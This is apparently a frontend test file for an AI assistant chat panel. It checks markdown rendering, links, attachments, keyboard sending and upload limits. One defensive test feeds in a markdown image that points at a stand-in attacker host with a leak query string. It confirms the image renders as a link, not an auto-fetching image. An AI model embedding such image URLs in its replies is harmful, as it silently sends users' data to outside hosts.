import { cleanup, fireEvent, render, screen, waitFor } from '@testing-library/react'
import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest'

import { ApiError, api } from '../api/client'
import type { TurnView } from '../api/assistantTypes'
import type { UserSettings } from '../api/userTypes'
import type { MutationResponse } from '../api/types'
import { useAppStore } from '../store/appStore'
import { useAssistantStore } from '../store/assistantStore'
import { useCanvasStore } from '../store/canvasStore'
import { useToastStore } from '../store/toastStore'
import { useUserStore } from '../store/userStore'
import { useWindowStore } from '../store/windowStore'
import { AssistantPanel } from './AssistantPanel'

const user: UserSettings = {
  version: 1,
  appearance: { theme: 'auto', accent: 'blue', text_size: 'default' },
  assistant_model: 'zai',
  pins: [],
}

const turn = (overrides: Partial<TurnView> & { turn_id: string }): TurnView => ({
  project: 'demo',
  status: 'finished',
  created_at: '2026-09-16T10:00:00Z',
  finished_at: '2026-09-16T10:00:30Z',
  requested_by: { kind: 'user', id: 'local' },
  model: 'fake-assistant',
  user_text: 'add an agent',
  attachments: [],
  reply_text: null,
  messages: [],
  changes: [],
  changelog: 'no changes',
  usage: { prompt_tokens: 900, completion_tokens: 100, cached_tokens: 0 },
  usage_known: true,
  cache_reported: false,
  compactions: [],
  context_tokens: null,
  iterations: 3,
  reason: null,
  steps: [],
  ...overrides,
})

/** Seeds the store the way a socket session leaves it: these turns, and
 *  `seq` as the high-water mark. */
function seedTurns(turns: TurnView[], seq = 0) {
  useAssistantStore.setState({ turns: Object.fromEntries(turns.map((t) => [t.turn_id, t])), seq })
}

beforeEach(() => {
  useAssistantStore.getState().resetTurns()
  useCanvasStore.getState().reset()
  useWindowStore.getState().reset()
  useToastStore.getState().reset()
  useUserStore.setState({ settings: user })
})

afterEach(() => {
  cleanup()
  vi.restoreAllMocks()
})

describe('AssistantPanel', () => {
  it('renders a reply as markdown and skips a blank entry', () => {
    seedTurns(
      [turn({ turn_id: 't1', messages: ['', 'I wrote **report.md** for you.'] })],
      1,
    )
    const { container } = render(<AssistantPanel projectId="demo" onOpenSettings={() => {}} />)

    expect(container.querySelector('strong')?.textContent).toBe('report.md')
    // The blank entry rendered nothing — exactly one reply div exists.
    expect(container.querySelectorAll('.turn-reply')).toHaveLength(1)
  })

  it('opens a web link of a reply in a new tab', () => {
    seedTurns([turn({ turn_id: 't1', messages: ['See [the docs](https://example.com/docs).'] })], 1)
    render(<AssistantPanel projectId="demo" onOpenSettings={() => {}} />)
    const link = screen.getByRole('link', { name: 'the docs' })
    expect(link.getAttribute('target')).toBe('_blank')
    expect(link.getAttribute('rel')).toBe('noopener noreferrer')
  })

  it('opens a project file a reply links to in a file window', async () => {
    vi.spyOn(api, 'listFolder').mockRejectedValue(new ApiError(404, 'not_found', 'not a folder'))
    seedTurns([turn({ turn_id: 't1', messages: ['See [the report](files/report.md).'] })], 1)
    render(<AssistantPanel projectId="demo" onOpenSettings={() => {}} />)
    fireEvent.click(screen.getByRole('button', { name: 'the report' }))
    await vi.waitFor(() => expect(useWindowStore.getState().windows['files/report.md']).toBeDefined())
  })

  // Fix round 1, Important 1: an <img> left as one auto-fetches the instant
  // the reply renders — no click, no confirmation, a silent side-channel a
  // reply's own (untrusted) source could exploit.
  it('renders a markdown image as a link, never an <img> (no auto-fetch)', () => {
    seedTurns(
      [turn({ turn_id: 't1', messages: ['![diagram](http://attacker.example/x.png?leak=1)'] })],
      1,
    )
    const { container } = render(<AssistantPanel projectId="demo" onOpenSettings={() => {}} />)

    expect(container.querySelector('img')).toBeNull()
    const link = screen.getByRole('link', { name: 'image: diagram ↗' })
    expect(link.getAttribute('href')).toBe('http://attacker.example/x.png?leak=1')
    expect(link.getAttribute('target')).toBe('_blank')
    expect(link.getAttribute('rel')).toBe('noopener noreferrer')
  })

  it('shows the footer of a finished turn: time, tokens, cost', () => {
    seedTurns([turn({ turn_id: 't1' })], 1)
    render(<AssistantPanel projectId="demo" onOpenSettings={() => {}} />)
    expect(screen.getByText('30 s · 1,000 tokens · —')).toBeTruthy()
  })

  it('says the tokens are not known when the provider reported none', () => {
    seedTurns([turn({ turn_id: 't1', usage_known: false })], 1)
    render(<AssistantPanel projectId="demo" onOpenSettings={() => {}} />)
    expect(screen.getByText('30 s · tokens unknown · —')).toBeTruthy()
  })

  it('renders a tool call/result as a card, collapsed by default', () => {
    seedTurns(
      [
        turn({
          turn_id: 't1',
          steps: [
            { kind: 'tool_call', iteration: 1, text: 'add_node {"type": "agent"}', tool: 'add_node', is_error: false },
            { kind: 'tool_result', iteration: 1, text: 'add_node: ok — created n1', tool: 'add_node', is_error: false },
          ],
        }),
      ],
      1,
    )
    render(<AssistantPanel projectId="demo" onOpenSettings={() => {}} />)

    // The outer steps disclosure is itself collapsed for a finished turn.
    fireEvent.click(screen.getByRole('button', { name: '▸ 2 steps' }))

    expect(screen.getByText('add_node')).toBeTruthy()
    expect(screen.getByText('add_node — ok')).toBeTruthy()
    expect(screen.queryByText('add_node {"type": "agent"}')).toBeNull()

    fireEvent.click(screen.getByText('add_node'))
    expect(screen.getByText('add_node {"type": "agent"}')).toBeTruthy()
  })

  it('shows a sent turn\'s attachments, with the image notice on a picture', () => {
    seedTurns(
      [turn({ turn_id: 't1', attachments: ['files/report.md', 'files/photo.png'] })],
      1,
    )
    render(<AssistantPanel projectId="demo" onOpenSettings={() => {}} />)

    expect(screen.getByRole('button', { name: 'report.md' })).toBeTruthy()
    expect(screen.getByRole('button', { name: 'photo.png' })).toBeTruthy()
    expect(screen.getByText('the model sees the file name, not the image')).toBeTruthy()

    fireEvent.click(screen.getByRole('button', { name: 'report.md' }))
    expect(useWindowStore.getState().windows['files/report.md']).toBeDefined()
  })

  it('Enter sends; Shift+Enter does not', () => {
    const startSpy = vi.spyOn(api, 'startTurn').mockResolvedValue(turn({ turn_id: 't1', user_text: 'hello' }))
    render(<AssistantPanel projectId="demo" onOpenSettings={() => {}} />)

    const textarea = screen.getByPlaceholderText('Ask the Assistant')
    fireEvent.change(textarea, { target: { value: 'hello' } })
    fireEvent.keyDown(textarea, { key: 'Enter', shiftKey: true })
    expect(startSpy).not.toHaveBeenCalled()

    fireEvent.keyDown(textarea, { key: 'Enter' })
    expect(startSpy).toHaveBeenCalledWith('demo', 'hello', [])
  })

  // Fix round 1, Important 3: an IME (typing Japanese, Chinese, Korean, …)
  // commits its candidate with an Enter that must land in the text, not
  // submit the turn — `isComposing` is still true on that keydown.
  it('a composing Enter (IME) does not send', () => {
    const startSpy = vi.spyOn(api, 'startTurn').mockResolvedValue(turn({ turn_id: 't1' }))
    render(<AssistantPanel projectId="demo" onOpenSettings={() => {}} />)

    const textarea = screen.getByPlaceholderText('Ask the Assistant')
    fireEvent.change(textarea, { target: { value: 'こんにちは' } })
    fireEvent.keyDown(textarea, { key: 'Enter', isComposing: true })
    expect(startSpy).not.toHaveBeenCalled()
  })

  it('keeps the draft when sending fails', async () => {
    vi.spyOn(api, 'startTurn').mockRejectedValue(new Error('offline'))
    render(<AssistantPanel projectId="demo" onOpenSettings={() => {}} />)

    const textarea = screen.getByPlaceholderText('Ask the Assistant') as HTMLTextAreaElement
    fireEvent.change(textarea, { target: { value: 'hello' } })
    fireEvent.keyDown(textarea, { key: 'Enter' })

    await waitFor(() => expect(useToastStore.getState().toasts).toHaveLength(1))
    expect(textarea.value).toBe('hello')
  })

  it('attaches a project file from the + menu, and sends it with the turn', async () => {
    vi.spyOn(api, 'fileIndex').mockImplementation(async (_p, root) => ({
      root,
      truncated: false,
      paths: root === 'files' ? ['files/plan.md'] : [],
    }))
    const startSpy = vi.spyOn(api, 'startTurn').mockResolvedValue(turn({ turn_id: 't1' }))
    render(<AssistantPanel projectId="demo" onOpenSettings={() => {}} />)

    fireEvent.click(screen.getByRole('button', { name: 'Add' }))
    fireEvent.click(screen.getByRole('menuitem', { name: 'Attach a project file…' }))
    fireEvent.click(await screen.findByRole('option', { name: /plan\.md/ }))
    expect(screen.getByRole('button', { name: /Remove plan.md/ })).toBeTruthy()

    const textarea = screen.getByPlaceholderText('Ask the Assistant')
    fireEvent.change(textarea, { target: { value: 'use this' } })
    fireEvent.keyDown(textarea, { key: 'Enter' })

    expect(startSpy).toHaveBeenCalledWith('demo', 'use this', ['files/plan.md'])
  })

  // Fix round 1, Important 2: the cap must be checked before any file is
  // imported — an import writes to disk, creates a canvas Input node and a
  // history entry, so refusing after the fact would still have done all of
  // that for a file the turn was never going to carry.
  it('refuses the whole upload when it would cross the attachment cap, before any import', async () => {
    const importSpy = vi.spyOn(api, 'importFiles')
    render(<AssistantPanel projectId="demo" onOpenSettings={() => {}} />)

    const fileInput = screen.getByLabelText('Upload a file') as HTMLInputElement
    const files = Array.from({ length: 21 }, (_, i) => new File(['x'], `f${i}.txt`))
    fireEvent.change(fileInput, { target: { files } })

    await waitFor(() => expect(useToastStore.getState().toasts).toHaveLength(1))
    expect(useToastStore.getState().toasts[0].message).toBe(
      'A turn may carry at most 20 attachments (0 already attached); none of these 21 were uploaded.',
    )
    expect(importSpy).not.toHaveBeenCalled()
  })

  it('Manage models… opens Settings at Models', () => {
    const onOpenSettings = vi.fn()
    useAppStore.setState({ models: [] })
    render(<AssistantPanel projectId="demo" onOpenSettings={onOpenSettings} />)
    fireEvent.click(screen.getByRole('button', { name: /Assistant model/ }))
    fireEvent.click(screen.getByRole('menuitem', { name: 'Manage models…' }))
    expect(onOpenSettings).toHaveBeenCalledWith('models')
  })

  it('shows the working spark at the end of a running turn', () => {
    seedTurns([turn({ turn_id: 't1', status: 'running', finished_at: null })], 1)
    render(<AssistantPanel projectId="demo" onOpenSettings={() => {}} />)
    expect(screen.getByTestId('working-indicator')).toBeTruthy()
    expect(screen.queryByTestId('turn-footer')).toBeNull()
  })

  it('shows a Load older button when more turns remain and the list does not overflow', async () => {
    useAssistantStore.getState().resyncTurns([turn({ turn_id: 't1' })], true)
    const olderSpy = vi.spyOn(api, 'listTurns').mockResolvedValue({
      turns: [turn({ turn_id: 't0', created_at: '2026-09-16T09:00:00Z' })],
      has_more: false,
    })
    render(<AssistantPanel projectId="demo" onOpenSettings={() => {}} />)

    const button = screen.getByRole('button', { name: 'Load older' })
    fireEvent.click(button)
    await waitFor(() => expect(olderSpy).toHaveBeenCalledWith('demo', 't1'))
  })

  it('sends importFiles-derived attachments via the mutation response, not the file name', async () => {
    const mutation: MutationResponse = {
      project: {
        id: 'demo',
        canvas: {
          nodes: [
            { id: 'n1', type: 'input', label: 'photo.png', path: 'files/photo-1.png', status: 'ok', description: null, parent: null, position: { x: 80, y: 80 }, resolved_path: null, stale: null, template_error: null },
          ],
          edges: [],
        },
        not_on_canvas: [], not_on_canvas_hidden: 0, not_declared: [], not_declared_hidden: 0,
      },
      node_id: null,
      edge_id: null, renamed: {},
    }
    vi.spyOn(api, 'importFiles').mockResolvedValue(mutation)
    const startSpy = vi.spyOn(api, 'startTurn').mockResolvedValue(turn({ turn_id: 't1' }))
    render(<AssistantPanel projectId="demo" onOpenSettings={() => {}} />)

    const fileInput = screen.getByLabelText('Upload a file') as HTMLInputElement
    const file = new File(['x'], 'photo.png', { type: 'image/png' })
    fireEvent.change(fileInput, { target: { files: [file] } })

    expect(await screen.findByText('photo-1.png')).toBeTruthy()

    const textarea = screen.getByPlaceholderText('Ask the Assistant')
    fireEvent.change(textarea, { target: { value: 'look at this' } })
    fireEvent.keyDown(textarea, { key: 'Enter' })
    expect(startSpy).toHaveBeenCalledWith('demo', 'look at this', ['files/photo-1.png'])
  })
})
